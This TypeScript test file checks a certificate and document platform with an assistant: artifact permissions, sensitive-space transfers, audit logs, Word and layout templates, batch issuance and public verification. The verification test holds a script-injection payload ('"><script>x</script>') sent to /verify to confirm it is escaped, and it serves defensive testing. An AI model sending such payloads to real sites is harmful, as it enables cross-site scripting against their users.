    const personal = must(await tool(s, f.ids.mem!, "create_artifact", { title: "ملخص", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_plain }], spaceId: f.spaces.P_mem }));
    expect(personal.spaceIds).toEqual([f.spaces.P_mem]);
    const sens = must(await tool(s, f.ids.mem!, "create_artifact", { title: "حساس", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_sens }] }));
    expect(sens.spaceIds).toEqual([f.spaces.S_sens]);
    expect(sens.content).toContain("حسّاسة");
    const out = await tool(s, f.ids.mem!, "create_artifact", { title: "تسريب", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_sens }], spaceId: f.spaces.P_mem });
    expect(out.ok).toBe(false);
    const mixed = await tool(s, f.ids.mem!, "create_artifact", { title: "دمج", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_sens }, { type: "file", id: f.files.S_plain }] });
    expect(mixed.ok).toBe(false);
    const multi = must(await tool(s, f.ids.mem!, "create_artifact", { title: "متعدد", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_every }, { type: "file", id: f.files.S_plain }] }));
    expect(multi.spaceIds).toEqual([f.spaces.P_mem]);
  });

  test("sources the user can't read, or outside the turn's scope, are refused", async () => {
    expect((await tool(s, f.ids.out!, "create_artifact", { title: "x", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_plain }] })).ok).toBe(false);
    expect((await tool(s, f.ids.mem!, "create_artifact", { title: "x", kind: "markdown", content: "x", sources: [{ type: "file", id: f.files.S_plain }] }, [f.spaces.S_every])).ok).toBe(false);
  });

  test("an output from a sensitive space leaves it only with its manager's approval", async () => {
    const r = must(await tool(s, f.ids.mem!, "create_artifact", { title: "تقرير حساس", kind: "markdown", content: "x", sources: [{ type: "recordSet", id: o.sets.S_sens }] }));
    const id = r.artifactIds[0];
    expect((await s.call("mutation", "artifacts:move", { artifactId: id, toSpaceId: f.spaces.P_mem }, T("mem"))).ok).toBe(false);
    const transferId = must(await s.call("mutation", "artifacts:requestTransfer", { artifactId: id, toSpaceId: f.spaces.P_mem }, T("mem")));
    const pending = must(await s.call("query", "artifacts:transfers", { spaceId: f.spaces.S_sens }, T("mgr")));
    expect(pending.some((p: any) => p._id === transferId)).toBe(true);
    expect((await s.call("mutation", "artifacts:decideTransfer", { transferId, approve: true }, T("mem"))).ok).toBe(false);
    must(await s.call("mutation", "artifacts:decideTransfer", { transferId, approve: true }, T("mgr")));
    const mine = must(await s.call("query", "artifacts:list", { spaceId: f.spaces.P_mem }, T("mem")));
    expect(mine.some((a: any) => a._id === id && a.classification === "sensitive")).toBe(true);
    const log = must(await s.call("query", "audit:list", { spaceId: f.spaces.S_sens }, T("mgr")));
    expect(log.some((e: any) => e.action === "artifact.transfer_approve" && e.resourceId === id)).toBe(true);
  });

  test("update_artifact adds versions; old versions stay readable", async () => {
    const r = must(await tool(s, f.ids.mem!, "create_artifact", { title: "مسودة", kind: "markdown", content: "v1" }));
    const id = r.artifactIds[0];
    must(await tool(s, f.ids.mem!, "update_artifact", { artifactId: id, content: "v2", note: "تعديل" }));
    const v = must(await s.call("query", "artifacts:versions", { artifactId: id }, T("mem")));
    expect(v.versions.map((x: any) => x.version)).toEqual([2, 1]);
    expect(must(await s.call("mutation", "artifacts:open", { artifactId: id, version: 1 }, T("mem"))).content).toBe("v1");
    expect(must(await s.call("mutation", "artifacts:open", { artifactId: id }, T("mem"))).content).toBe("v2");
    expect((await tool(s, f.ids.out!, "update_artifact", { artifactId: id, content: "hijack" })).ok).toBe(false);
  });

  test("a table's columns are renamed or dropped without resending its rows; an update with no content says what to send", async () => {
    const r = must(await tool(s, f.ids.mem!, "create_artifact", { title: "منافسات", kind: "table", table: { columns: ["الاسم", "السعر", "الحالة"], rows: [["أ", 300, 13], ["ب", 300, 82]] } }));
    const id = r.artifactIds[0];
    // What the gov demo's model sent seven times: only the id and a note.
    const bare = await tool(s, f.ids.mem!, "update_artifact", { artifactId: id, note: "إعادة تسمية" });
    expect(bare.ok).toBe(false);
    expect(JSON.stringify(bare)).toContain("renameColumns");
    expect(JSON.stringify(bare)).toContain("الاسم، السعر، الحالة");
    must(await tool(s, f.ids.mem!, "update_artifact", { artifactId: id, renameColumns: { السعر: "قيمة التقديم" }, removeColumns: ["الحالة"] }));
    const t = JSON.parse(must(await s.call("mutation", "artifacts:open", { artifactId: id }, T("mem"))).content);
    expect(t).toEqual({ columns: ["الاسم", "قيمة التقديم"], rows: [["أ", 300], ["ب", 300]] });
    const wrong = await tool(s, f.ids.mem!, "update_artifact", { artifactId: id, removeColumns: ["غير موجود"] });
    expect(JSON.stringify(wrong)).toContain("الأعمدة: الاسم، قيمة التقديم");
  });

  test("tables export to CSV (UTF-8 BOM) and XLSX", async () => {
    const r = must(await tool(s, f.ids.mem!, "create_artifact", { title: "درجات", kind: "table", table: { columns: ["الاسم", "الدرجة"], rows: [["سارة", 95], ["علي, \"ب\"", 80]] } }));
    const id = r.artifactIds[0];
    const csv = must(await s.call("action", "artifacts:exportTable", { artifactId: id, format: "csv" }, T("mem")));
    const text = Buffer.from(csv.base64, "base64").toString("utf8");
    expect(text.startsWith("﻿الاسم,الدرجة\r\nسارة,95\r\n")).toBe(true);
    expect(text).toContain('"علي, ""ب"""');
    const x = must(await s.call("action", "artifacts:exportTable", { artifactId: id, format: "xlsx" }, T("mem")));
    const ExcelJS = (await import("exceljs")).default;
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(Buffer.from(x.base64, "base64") as any);
    expect(wb.worksheets[0]!.getRow(2).values).toEqual([undefined, "سارة", 95]);
  });

  test("opening an output in a sensitive space is audited", async () => {
    must(await s.call("mutation", "artifacts:open", { artifactId: o.artifacts.S_sens }, T("rdr")));
    const log = must(await s.call("query", "audit:list", { spaceId: f.spaces.S_sens }, T("mgr")));
    expect(log.some((e: any) => e.action === "artifact.open" && e.userId === f.ids.rdr)).toBe(true);
  });
});

describe("verification and the subject's own documents", () => {
  test("GET /verify?code= confirms a real document without sign-in; a wrong code doesn't", async () => {
    const d = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_sens }, T("mgr"))).find((x: any) => x._id === o.docs.S_sens);
    const ok = await s.get(`/verify?code=${encodeURIComponent(d.verifyCode)}`);
    expect(ok.status).toBe(200);
    expect(ok.text).toContain(d.serial);
    expect(ok.text).toContain(d.sha256);
    expect(ok.text).not.toContain("موظف mem"); // no personal data on the public page
    expect(ok.headers.get("content-security-policy")).toContain("default-src 'none'");
    const bad = await s.get(`/verify?code=ZZZZ-ZZZZ-ZZZZ`);
    expect(bad.status).toBe(404);
    const xss = await s.get(`/verify?code=${encodeURIComponent('"><script>x</script>')}`);
    expect(xss.text).not.toContain("<script>x</script>");
    expect(must(await s.call("query", "documents:verify", { code: d.verifyCode.toLowerCase() }))).toMatchObject({ valid: true, serial: d.serial });
  });

  test("POST /verify with the PDF says whether this exact file was issued", async () => {
    const bytes = await downloadDoc(T("mem")!, o.docs.S_plain!);
    const ok = await fetch(`${s.url}/verify`, { method: "POST", body: bytes });
    expect(ok.status).toBe(200);
    expect((await ok.json()).valid).toBe(true);
    const tampered = bytes.slice();
    tampered[tampered.length - 20] ^= 1;
    const bad = await fetch(`${s.url}/verify`, { method: "POST", body: tampered });
    expect((await bad.json()).valid).toBe(false);
  });

  test("the subject can download their own certificate from a space they're not in; others can't", async () => {
    // A certificate for out, issued in S_plain (out is not a member there).
    const recordId = await o.recordOf("S_plain", IDS.out, "السلامة المهنية");
    let d = must(await s.call("mutation", "documents:request", { templateId: o.templates.S_plain, recordId }, T("mem")));
    if (d.status === "draft") must(await s.call("mutation", "documents:approve", { documentId: d.documentId }, T("mgr")));
    if (d.status !== "issued") must(await s.call("action", "documents:issue", { documentId: d.documentId }, T("mgr")));
    const mine = must(await s.call("query", "records:mine", {}, T("out")));
    expect(mine.documents.some((x: any) => x._id === d.documentId)).toBe(true);
    const bytes = await downloadDoc(T("out")!, d.documentId);
    expect(new TextDecoder().decode(bytes.slice(0, 5))).toBe("%PDF-");
    expect((await s.call("mutation", "documents:requestDownload", { documentId: d.documentId }, T("rdr"))).ok).toBe(true); // rdr reads S_plain
    // tmp is active, not in S_plain, no number: nothing.
    const tmpToken = (await s.auth("signIn", f.emails.tmp!, "password-123")).token;
    expect((await s.call("mutation", "documents:requestDownload", { documentId: d.documentId }, tmpToken)).ok).toBe(false);
  });

  test("download links are single-use and storage ids never reach the client", async () => {
    const link = must(await s.call("mutation", "documents:requestDownload", { documentId: o.docs.S_plain }, T("mem")));
    expect((await s.get(link)).status).toBe(200);
    expect((await s.get(link)).status).toBe(404);
    const texts = [];
    for (const sp of ["S_plain", "S_every", "S_sens"] as const) {
      texts.push(JSON.stringify(await s.call("query", "documents:list", { spaceId: f.spaces[sp] }, T("mgr"))));
      texts.push(JSON.stringify(await s.call("query", "templates:versions", { templateId: o.templates[sp] }, T("mgr"))));
      texts.push(JSON.stringify(await s.call("query", "records:imports", { recordSetId: o.sets[sp] }, T("mgr"))));
      texts.push(JSON.stringify(await s.call("query", "artifacts:list", { spaceId: f.spaces[sp] }, T("mgr"))));
    }
    texts.push(JSON.stringify(await s.call("query", "records:mine", {}, T("mem"))));
    const all = texts.join("\n");
    expect(all).not.toContain("storageId");
    expect(all).not.toContain("/api/storage/");
  });
});

// Last: it issues more certificates for mem, which earlier tests count.
describe("plans/17 §4: issue in batches, approval and issue in one act", () => {
  /** A new approved template on S_plain's courses: no document exists for it yet. */
  async function freshTemplate(name: string) {
    const saved = must(
      await s.call(
        "action",
        "templates:saveVersion",
        { spaceId: f.spaces.S_plain, name, layout: layoutFor("شهادة"), fieldsSchema: FIELDS, dataBinding: { recordSetId: o.sets.S_plain, fields: { name: "name", course: "course", date: "date" } } },
        T("mgr"),
      ),
    );
    must(await s.call("mutation", "templates:approveVersion", { templateId: saved.templateId, version: saved.version }, T("mgr")));
    return saved;
  }

  test("rows without a document, drafts for all by a member, one approve-and-issue by the manager", async () => {
    const saved = await freshTemplate("شهادة الدفعة");
    const before = must(await s.call("query", "documents:rowsForTemplate", { templateId: saved.templateId }, T("mem")));
    expect(before.counts).toEqual({ none: 4, draft: 0, approved: 0, issued: 0 });
    expect(before.rows[0].data).toEqual({ name: "موظف mem", course: "إدارة المشاريع", date: "2026-01-15" });
    const ids = before.rows.map((r: any) => r.recordId);

    const made = must(await s.call("mutation", "documents:requestMany", { templateId: saved.templateId, recordIds: ids }, T("mem")));
    expect(made.created).toBe(4);
    expect(must(await s.call("mutation", "documents:requestMany", { templateId: saved.templateId, recordIds: ids }, T("mem"))).created).toBe(0);
    const docIds = made.documents.map((d: any) => d.documentId);

    // A member can't approve, and nothing is approved by the attempt.
    expect((await s.call("action", "documents:approveAndIssue", { documentIds: docIds }, T("mem"))).ok).toBe(false);
    expect(must(await s.call("query", "documents:rowsForTemplate", { templateId: saved.templateId }, T("mem"))).counts.draft).toBe(4);

    const res = must(await s.call("action", "documents:approveAndIssue", { documentIds: docIds }, T("mgr")));
    expect(res.failed).toEqual([]);
    expect(new Set(res.issued.map((x: any) => x.serial)).size).toBe(4);
    const after = must(await s.call("query", "documents:rowsForTemplate", { templateId: saved.templateId }, T("mem")));
    expect(after.counts).toEqual({ none: 0, draft: 0, approved: 0, issued: 4 });
    const list = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_plain }, T("mgr"))).filter((d: any) => docIds.includes(d._id));
    expect(list.every((d: any) => d.status === "issued" && d.approvedByName === "موظف mgr")).toBe(true);
    // Issuing again returns the same documents, not new ones.
    const again = must(await s.call("action", "documents:approveAndIssue", { documentIds: docIds }, T("mgr")));
    expect(again.issued.map((x: any) => x.serial).sort()).toEqual(res.issued.map((x: any) => x.serial).sort());
  });

  test("a rejected document is reported, the rest of the batch is issued", async () => {
    const t = (await freshTemplate("شهادة الرفض")).templateId;
    const rows = must(await s.call("query", "documents:rowsForTemplate", { templateId: t }, T("mgr"))).rows.filter((r: any) => r.status === "none");
    expect(rows.length).toBeGreaterThanOrEqual(2);
    const made = must(await s.call("mutation", "documents:requestMany", { templateId: t, recordIds: rows.slice(0, 2).map((r: any) => r.recordId) }, T("mem")));
    const [a, b] = made.documents.map((d: any) => d.documentId);
    must(await s.call("mutation", "documents:reject", { documentId: a }, T("mgr")));
    const res = must(await s.call("action", "documents:approveAndIssue", { documentIds: [a, b] }, T("mgr")));
    expect(res.issued.map((x: any) => x.documentId)).toEqual([b]);
    expect(res.failed.map((x: any) => ({ ...x, error: plainText(x.error) }))).toEqual([{ documentId: a, error: "المستند مرفوض" }]);
  });
});

describe("plans/17 §3: designing a certificate without JSON", () => {
  const binding = () => ({ recordSetId: o.sets.S_plain!, fields: { name: "name", course: "course", date: "date" } });
  // A 40×20 px PNG: a design uploaded as an image.
  const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAACgAAAAUCAIAAABwJOjsAAAACXBIWXMAAAsSAAALEgHS3X78AAAAJ0lEQVRIx2N8eqaBYSAAE8MAgVGLRy0etXjU4lGLRy0etXjUYvoDAHr2Aln1FmjtAAAAAElFTkSuQmCC", "base64");

  test("ready layouts: classic is the layout templates always started from; centered and blank; sized to a background", async () => {
    const parse = async (args: object) => JSON.parse(must(await s.call("query", "templates:suggestLayout", { title: "شهادة", fields: FIELDS, ...args }, T("mgr"))));
    const classic = await parse({});
    expect(classic.elements[0]).toEqual({ type: "rect", x: 24, y: 24, w: 794, h: 547, width: 2 });
    expect(classic.elements.find((e: any) => e.type === "field")).toEqual({ type: "field", field: "name", x: 560, y: 400, size: 18, align: "right", bold: true, maxWidth: 420 });
    const centered = await parse({ style: "centered" });
    expect(centered.elements.filter((e: any) => e.type === "field").every((e: any) => e.align === "center" && e.x === 421)).toBe(true);
    const blank = await parse({ style: "blank", page: { width: 595, height: 842 } });
    expect(blank.page).toEqual({ width: 595, height: 842 });
    expect(blank.elements.map((e: any) => e.type)).toEqual(["issuedDate", "serial", "verifyCode"]);
  });

  test("preview renders the certificate as it will print, with the first real row, and writes nothing", async () => {
    const docsBefore = must(await s.call("query", "documents:list", { spaceId: f.spaces.S_plain }, T("mgr"))).length;
    const r = must(await s.call("action", "templates:preview", { spaceId: f.spaces.S_plain, layout: layoutFor("شهادة"), fieldsSchema: FIELDS, dataBinding: binding() }, T("mgr")));
    expect(r.error).toBeNull();
    expect(r.image).toMatch(/^data:image\/png;base64,/);
    expect(r.page).toEqual({ width: 842, height: 595 });
    expect(r.sample).toEqual({ name: "موظف mem", course: "إدارة المشاريع", date: "2026-01-15" });
    expect(must(await s.call("query", "documents:list", { spaceId: f.spaces.S_plain }, T("mgr"))).length).toBe(docsBefore);
    const bad = must(await s.call("action", "templates:preview", { spaceId: f.spaces.S_plain, layout: "{", fieldsSchema: FIELDS, dataBinding: binding() }, T("mgr")));
    expect(bad).toMatchObject({ image: null });
    expect(plainText(bad.error)).toBe("تخطيط القالب ليس JSON صالحاً");
  });

  test("an image design becomes the background; a new version keeps it; previews use it", async () => {
    const storageId = await s.upload(T("mgr")!, new Uint8Array(PNG), "image/png");
    const fileId = must(await s.call("mutation", "files:create", { storageId, name: "تصميم.png", spaceId: f.spaces.S_plain }, T("mgr")));
    const layout = must(await s.call("query", "templates:suggestLayout", { title: "x", fields: FIELDS, style: "blank", page: { width: 842, height: 421 } }, T("mgr")));
    const v1 = must(await s.call("action", "templates:saveVersion", { spaceId: f.spaces.S_plain, name: "بخلفية صورة", layout, fieldsSchema: FIELDS, dataBinding: binding(), backgroundFileId: fileId }, T("mgr")));
    const v2 = must(await s.call("action", "templates:saveVersion", { spaceId: f.spaces.S_plain, templateId: v1.templateId, name: "بخلفية صورة", layout, fieldsSchema: FIELDS, dataBinding: binding(), keepBackground: true }, T("mgr")));
    expect(v2.version).toBe(2);
    const vs = must(await s.call("query", "templates:versions", { templateId: v1.templateId }, T("mgr"))).versions;
    expect(vs.map((x: any) => x.hasBackground)).toEqual([true, true]);
    expect(vs[0].bodySha256).toBe(vs[1].bodySha256);
    const p = must(await s.call("action", "templates:preview", { spaceId: f.spaces.S_plain, templateId: v1.templateId, keepBackground: true, layout, fieldsSchema: FIELDS, dataBinding: binding() }, T("mgr")));
    expect(p.page).toEqual({ width: 842, height: 421 }); // the image's proportions, 842 pt wide
    // Without keepBackground a new version has none.
    const v3 = must(await s.call("action", "templates:saveVersion", { spaceId: f.spaces.S_plain, templateId: v1.templateId, name: "بخلفية صورة", layout, fieldsSchema: FIELDS, dataBinding: binding() }, T("mgr")));
    expect(must(await s.call("query", "templates:versions", { templateId: v1.templateId }, T("mgr"))).versions.find((x: any) => x.version === v3.version).hasBackground).toBe(false);
  });

  test("a background that is neither PDF nor image is refused", async () => {
    const r = await s.call("action", "templates:saveVersion", { spaceId: f.spaces.S_plain, name: "x", layout: layoutFor("x"), fieldsSchema: FIELDS, dataBinding: binding(), backgroundFileId: f.files.S_plain }, T("mgr"));
    expect(errOf(r)).toContain("الخلفية تكون PDF أو صورة PNG أو JPG");
  });
});

describe("plans/17 §3 (Word): the certificate is a Word file with {{variables}}", () => {
  let docx: string;
  beforeAll(async () => {
    const { sampleDocx } = await import("../onebase/lib/docxTemplate");
    // «التاريخ» matches no column; «full_namne» is a typo.
    docx = Buffer.from(await sampleDocx("شهادة وورد", ["الاسم", "الدورة", "التاريخ", "full_namne"])).toString("base64");
  });
  const base = () => ({ spaceId: f.spaces.S_plain, recordSetId: o.sets.S_plain });

  test("variables are matched to columns by name; unmatched ones are listed; reserved ones are recognised", async () => {
    const a = must(await s.call("action", "templates:analyzeWord", { ...base(), dataBase64: docx }, T("mgr")));
    expect(a.variables).toEqual([
      { name: "الاسم", reserved: null, column: "name" },
      { name: "الدورة", reserved: null, column: "course" },
      { name: "التاريخ", reserved: null, column: null },
      { name: "full_namne", reserved: null, column: null },
      { name: "الرقم_التسلسلي", reserved: "serial", column: null },
      { name: "رمز_التحقق", reserved: "verifyCode", column: null },
      { name: "تاريخ_الإصدار", reserved: "issuedDate", column: null },
    ]);
    expect(a.unmatched).toEqual(["التاريخ", "full_namne"]);
  });

  test("saving with an unmatched variable is refused, naming it; preview renders the first row", async () => {
    const r = await s.call("action", "templates:saveWord", { ...base(), dataBase64: docx, name: "وورد" }, T("mgr"));
    expect(errOf(r)).toContain("{{التاريخ}}");
    const mapping = { التاريخ: "date", full_namne: "name" };
    const p = must(await s.call("action", "templates:previewWord", { ...base(), dataBase64: docx, mapping }, T("mgr")));
    expect(p.error).toBeNull();
    expect(p.image).toMatch(/^data:image\/png;base64,/);
  }, 60_000);

  test("save, approve, issue: the PDF is the Word file filled from the record; verification works; reproduce is for layouts only", async () => {
    const mapping = { التاريخ: "date", full_namne: "name" };
    const saved = must(await s.call("action", "templates:saveWord", { ...base(), dataBase64: docx, name: "شهادة وورد", mapping }, T("mgr")));
    const v = must(await s.call("query", "templates:versions", { templateId: saved.templateId }, T("mgr"))).versions[0];
    expect(v.format).toBe("docx");
    expect(v.fieldsSchema.map((x: any) => x.label)).toEqual(["الاسم", "الدورة", "التاريخ", "full_namne"]);
    must(await s.call("mutation", "templates:approveVersion", { templateId: saved.templateId, version: saved.version }, T("mgr")));
    const rows = must(await s.call("query", "documents:rowsForTemplate", { templateId: saved.templateId }, T("mgr"))).rows;
    const out = rows.find((r: any) => r.subjectRef === IDS.out);
    const made = must(await s.call("mutation", "documents:requestMany", { templateId: saved.templateId, recordIds: [out.recordId] }, T("mgr")));
    const res = must(await s.call("action", "documents:approveAndIssue", { documentIds: [made.documents[0].documentId] }, T("mgr")));
    expect(res.failed).toEqual([]);
    const pdf = await downloadDoc(T("mgr")!, made.documents[0].documentId);
    expect(new TextDecoder().decode(pdf.slice(0, 5))).toBe("%PDF-");
    const facts = must(await s.call("query", "documents:verify", { code: res.issued[0].verifyCode }, T("out")));
    expect(facts).toMatchObject({ valid: true, serial: res.issued[0].serial, sha256: sha(pdf) });
    expect(errOf(await s.call("action", "documents:reproduce", { documentId: made.documents[0].documentId }, T("mgr")))).toContain("لقوالب التخطيط فقط");
    // The text of the PDF: the record's values in the places of the variables.
    const { mkdtempSync, writeFileSync } = await import("node:fs");
    const dir = mkdtempSync("/tmp/onespace-test-");
    writeFileSync(`${dir}/c.pdf`, pdf);
    // pdftotext wraps runs in bidi marks (U+202A–U+202E, U+200E/F): drop them to compare text.
    const text = (await new Response(Bun.spawn(["pdftotext", `${dir}/c.pdf`, "-"]).stdout).text()).replace(/[\u200E\u200F\u202A-\u202E]/g, "");
    expect(text).toContain("موظف out");
    expect(text).toContain("السلامة المهنية");
    expect(text).toContain(res.issued[0].serial);
    expect(text).not.toContain("{{");
  }, 90_000);

  test("a new version can keep the current file; the file can be downloaded back; the sample file has the set's columns", async () => {
    const mapping = { التاريخ: "date", full_namne: "name" };
    const v1 = must(await s.call("action", "templates:saveWord", { ...base(), dataBase64: docx, name: "يبقى الملف", mapping }, T("mgr")));
    const v2 = must(await s.call("action", "templates:saveWord", { ...base(), templateId: v1.templateId, name: "يبقى الملف", mapping }, T("mgr")));
    expect(v2.version).toBe(2);
    const vs = must(await s.call("query", "templates:versions", { templateId: v1.templateId }, T("mgr"))).versions;
    expect(vs[0].docxSha256).toBe(vs[1].docxSha256);
    const back = must(await s.call("action", "templates:downloadWord", { templateId: v1.templateId }, T("mem")));
    expect(sha(Buffer.from(back.base64, "base64"))).toBe(vs[0].docxSha256);
    const { variablesOf } = await import("../onebase/lib/docxTemplate");
    const sample = must(await s.call("action", "templates:sampleWord", { ...base(), name: "نموذج" }, T("mgr")));
    expect(await variablesOf(Buffer.from(sample.base64, "base64"))).toEqual(["الاسم", "الدورة", "تاريخ الإتمام", "الساعات", "الرقم_التسلسلي", "رمز_التحقق", "تاريخ_الإصدار"]);
  });
});

describe("plans/17 §5: what the assistant does with records and certificates", () => {
  test("fill_template for several records: one draft each, existing ones not duplicated; the card names the template and the people", async () => {
    const saved = must(
      await s.call("action", "templates:saveVersion", { spaceId: f.spaces.S_plain, name: "شهادة المساعد", layout: layoutFor("شهادة"), fieldsSchema: FIELDS, dataBinding: { recordSetId: o.sets.S_plain, fields: { name: "name", course: "course", date: "date" } } }, T("mgr")),
    );
    must(await s.call("mutation", "templates:approveVersion", { templateId: saved.templateId, version: saved.version }, T("mgr")));
    const ids = [await o.recordOf("S_plain", IDS.mem, "إدارة المشاريع"), await o.recordOf("S_plain", IDS.out, "السلامة المهنية")];
    const card = must(await s.adminRun("toolHarness:prepare", { userId: f.ids.mem, name: "fill_template", args: { templateId: saved.templateId, recordIds: ids, name: "INJECTED" } }));
    expect(card.summary).toEqual({ template: "شهادة المساعد", count: 2, people: ["موظف mem", "موظف out"], existing: 0 });
    expect(card.templateId).toBe(saved.templateId);
    expect(card.name).toBeUndefined(); // only ids and the server's summary reach «نفّذ»
    const r = must(await tool(s, f.ids.mem!, "fill_template", card));
    expect(r.content).toContain("أُنشئت 2 مسودة");
    const again = must(await tool(s, f.ids.mem!, "fill_template", { templateId: saved.templateId, recordIds: ids }));
    expect(again.content).toContain("لم تُنشأ مسودات جديدة");
    const rows = must(await s.call("query", "documents:rowsForTemplate", { templateId: saved.templateId }, T("mgr")));
    expect(rows.counts.draft).toBe(2);
    // The model sees names, not ids: the exact name works, and the card says what already exists.
    const byName = must(await s.adminRun("toolHarness:prepare", { userId: f.ids.mem, name: "fill_template", args: { templateId: "«شهادة المساعد»", recordIds: ids } }));
    expect(byName.templateId).toBe(saved.templateId);
    expect(byName.summary.existing).toBe(2);
    const unknown = must(await s.adminRun("toolHarness:prepare", { userId: f.ids.mem, name: "fill_template", args: { templateId: "شهادة غير موجودة", recordIds: ids } }));
    expect(unknown.summary.error).toContain("لا يوجد قالب معتمد بهذا الاسم. القوالب المعتمدة:");
    expect(unknown.summary.error).toContain("«شهادة المساعد»");
    // Someone who can't write in the template's space gets nothing.
    expect((await tool(s, f.ids.out!, "fill_template", { templateId: saved.templateId, recordIds: ids })).ok).toBe(false);
  });

  test("propose_record_set: the card shows the server's analysis of the file; «نفّذ» creates the set; a non-manager can't", async () => {
    const data = Buffer.from(await xlsxBase64(COURSE_HEADERS, COURSE_ROWS), "base64");
    const storageId = await s.upload(T("mgr")!, new Uint8Array(data), "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet");
    const fileId = must(await s.call("mutation", "files:create", { storageId, name: "دورات_الربع_الأول.xlsx", spaceId: f.spaces.S_plain }, T("mgr")));
    const card = must(await s.adminRun("toolHarness:prepare", { userId: f.ids.mgr, name: "propose_record_set", args: { fileId } }));
    expect(card.name).toBe("دورات الربع الأول");
    expect(card.summary).toMatchObject({ space: "لجنة-المشتريات-QX71", rows: 4, owner: { header: "رقم الهوية", kind: "nationalId", matched: 2, distinct: 3 }, uniqueBy: ["رقم الهوية", "الدورة"], errors: [] });
    expect(card.summary.columns.map((c: any) => c.type)).toEqual(["text", "text", "text", "date", "number"]);
    const before = must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr"))).length;
    // mem reads the space but doesn't manage it.
    expect((await tool(s, f.ids.mem!, "propose_record_set", { fileId })).ok).toBe(false);
    const r = must(await tool(s, f.ids.mgr!, "propose_record_set", { ...card, summary: { columns: [{ header: "INJECTED" }] } }));
    expect(r.failed).toBeUndefined();
    expect(r.content).toContain("أُنشئ السجل «دورات الربع الأول»");
    const sets = must(await s.call("query", "records:sets", { spaceId: f.spaces.S_plain }, T("mgr")));
    expect(sets.length).toBe(before + 1);
    const made = sets.find((x: any) => x.name === "دورات الربع الأول");
    expect(made.columns.map((c: any) => c.header)).toEqual(COURSE_HEADERS); // from the file, not from the card's arguments
    expect(made.currentVersion).toBe(1);
  });

  test("propose_record_set: a file outside the turn's scope, or not Excel, is refused with a reason", async () => {
    const card = must(await s.adminRun("toolHarness:prepare", { userId: f.ids.mgr, name: "propose_record_set", args: { fileId: f.files.S_plain } }));
    expect(card.summary.errors.map(plainText)).toEqual(["السجلات تُنشأ من ملف Excel بصيغة ‎.xlsx"]);
    const out = must(await tool(s, f.ids.mgr!, "propose_record_set", { fileId: f.files.S_plain }, [f.spaces.S_every]));
    expect(out).toMatchObject({ failed: true, content: "الملف غير موجود أو لا تملك صلاحية الوصول إليه." });
  });

  test("my_records tells where to download issued certificates and whom to ask for the rest", async () => {
    const r = must(await tool(s, f.ids.mem!, "my_records", {}));
    const parsed = JSON.parse(r.content);
    expect(parsed.note).toContain("#/me");
    expect(parsed.records.map((x: any) => x.from)).toContain("لجنة-المشتريات-QX71");
  });
});

